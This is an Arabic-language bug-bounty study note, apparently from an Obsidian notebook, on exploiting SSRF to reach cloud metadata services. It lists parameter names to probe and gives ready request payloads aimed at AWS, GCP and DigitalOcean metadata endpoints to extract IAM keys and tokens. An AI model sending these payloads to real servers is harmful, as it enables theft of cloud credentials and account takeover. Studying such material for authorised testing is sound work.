> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[07-server-side-vulnerabilities/README|🖥️ ثغرات جانب الخادم]] / [[07-server-side-vulnerabilities/01-ssrf/README|📁 01-ssrf]]

---

# ☁️ استهداف بيانات السحابة التعريفية (Cloud Metadata 169.254.169.254)

> **المرحلة**: 07.1 | **الخطورة**: Critical | **متوسط المكافأة**: $3,000 - $15,000

---

## ⚡ فحص سريع في 60 ثانية (Burp Suite)
إذا وجدت معامل رابط مثل:
`url=`, `image_url=`, `avatar=`, `callback=`, `webhook=`, `feed=`, `pdf_url=`

استبدل القيمة برابط الميتاداتا السحابي:

### 1. بيئات Amazon AWS (IMDSv1):
```http
POST /api/generate-pdf HTTP/1.1
Host: target.com

{"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"}
```
إذا عاد السيرفر باسم الدور، اطلبه مباشرة لسحب مفاتيح `AccessKeyId`, `SecretAccessKey`, `Token` والسيطرة الكاملة على حساب الـ AWS!

### 2. بيئات Google Cloud Platform (GCP):
```http
{"url": "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"}
```
(قد تتطلب ترويسة `Metadata-Flavor: Google` إذا أمكن حقن الترويسات).

### 3. بيئات DigitalOcean:
```http
{"url": "http://169.254.169.254/metadata/v1.json"}
```
